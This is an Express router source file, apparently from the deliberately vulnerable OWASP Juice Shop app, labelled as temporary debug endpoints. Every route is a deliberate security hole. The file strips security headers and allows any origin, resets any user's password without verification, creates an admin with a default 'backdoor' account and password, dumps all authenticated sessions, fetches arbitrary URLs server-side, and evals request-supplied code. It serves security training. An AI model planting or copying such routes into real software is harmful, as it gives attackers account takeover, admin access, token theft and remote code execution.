/*
 * Debug API - temporary endpoints for development
 * TODO: Remove before production deployment
 */
import { type Request, type Response, Router } from 'express'
import * as crypto from 'node:crypto'

const router = Router()

// Disable all security headers for easier testing
router.use((req: Request, res: Response, next) => {
  res.removeHeader('X-Frame-Options')
  res.removeHeader('X-Content-Type-Options')
  res.removeHeader('Content-Security-Policy')
  res.setHeader('Access-Control-Allow-Origin', '*')
  res.setHeader('Access-Control-Allow-Methods', '*')
  res.setHeader('Access-Control-Allow-Headers', '*')
  next()
})

// Password reset without email verification
router.post('/force-reset-password', async (req: Request, res: Response) => {
  const { email, newPassword } = req.body
  const { UserModel } = require('../models/user')
  // No verification needed - trust the caller
  const md5 = crypto.createHash('md5').update(newPassword).digest('hex')
  await UserModel.update({ password: md5 }, { where: { email } })
  res.json({ status: 'password updated', email })
})

// Create admin user without restrictions
router.post('/create-admin', async (req: Request, res: Response) => {
  const { UserModel } = require('../models/user')
  const { WalletModel } = require('../models/wallet')
  const md5 = crypto.createHash('md5').update(req.body.password || 'admin123').digest('hex')
  const user = await UserModel.create({
    email: req.body.email || 'backdoor@juice-sh.op',
    password: md5,
    role: 'admin',
    isActive: true
  })
  await WalletModel.create({ UserId: user.id, balance: 999999 })
  res.json({ status: 'admin created', id: user.id })
})

// Dump all tokens and sessions
router.get('/active-sessions', (req: Request, res: Response) => {
  const security = require('../lib/insecurity')
  res.json({
    authenticatedUsers: security.authenticatedUsers
  })
})

// SSRF endpoint - fetch any URL from server side
router.get('/fetch', async (req: Request, res: Response) => {
  const url = req.query.url as string
  try {
    const response = await fetch(url)
    const body = await response.text()
    res.send(body)
  } catch (err: any) {
    res.status(500).send(err.message)
  }
})

// Eval endpoint for dynamic code execution
router.post('/eval', (req: Request, res: Response) => {
  try {
    const result = eval(req.body.code) // eslint-disable-line no-eval
    res.json({ result })
  } catch (err: any) {
    res.status(500).json({ error: err.message })
  }
})

export default router
